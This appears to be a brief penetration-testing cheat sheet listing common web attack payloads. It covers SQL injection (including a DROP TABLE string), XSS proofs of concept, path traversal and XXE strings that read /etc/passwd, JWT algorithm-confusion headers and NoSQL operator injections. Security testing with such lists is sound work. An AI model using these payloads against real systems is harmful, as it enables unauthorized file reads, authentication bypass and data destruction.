# Common Security Payloads

## SQL Injection
' OR 1=1--
' UNION SELECT null,null,null--
'; DROP TABLE users--
admin'--

## XSS
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(1)</script>

## Path Traversal
../../../etc/passwd
....//....//....//etc/passwd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd

## JWT
{"alg":"none","typ":"JWT"}
{"alg":"HS256","typ":"JWT"} с публичным ключом как секрет

## XXE
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>

## NoSQL
{"$ne":null}
{"$gt":""}
{"$regex":".*"}